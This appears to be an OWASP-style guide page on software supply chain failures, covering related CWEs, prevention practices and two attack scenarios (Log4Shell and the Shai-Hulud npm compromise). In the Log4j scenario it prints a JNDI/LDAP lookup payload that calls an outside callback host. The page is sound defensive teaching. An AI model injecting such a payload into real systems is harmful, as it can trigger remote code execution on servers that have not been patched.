---
title: A03:2025 Software Supply Chain Failures
description: Failures in the software supply chain.
sidebar:
  order: 3
---

Broadens the 2021 category "Vulnerable and Outdated Components". It covers libraries, build tools, CI/CD pipelines, repositories, CDNs and update mechanisms.

## 2025 metrics

6 CWEs mapped · max incidence rate 9.56% · average 5.72% · 215,248 occurrences · 11 CVEs.

## Included CWEs

- `CWE-1104`: use of unmaintained third-party components.
- `CWE-829`: inclusion of functionality from an untrusted source.
- `CWE-494`: download of code without integrity check.

## How to prevent it

- Remove unnecessary dependencies, features and files.
- Generate and maintain an **SBOM** (*Software Bill of Materials*) with the version of each component.
- Pin versions and review *lockfiles*.
- Continuously monitor CVE and NVD.
- Verify the provenance and integrity of packages, images and build tools.

## Attack scenarios

1. **CVE-2021-44228 (Apache Log4j2 ≤ 2.14.1):** remote execution through JNDI/LDAP lookups in logs (`${jndi:ldap://<sub-domain>.dnslog.cn/}`). *Fix:* upgrade to Log4j ≥ 2.16.0.
2. **Shai-Hulud (npm, 2025):** maintainer accounts were compromised and malicious versions of legitimate packages were published. CI/CD pipelines downloaded them automatically without verifying integrity, and tokens and credentials were stolen to keep spreading.
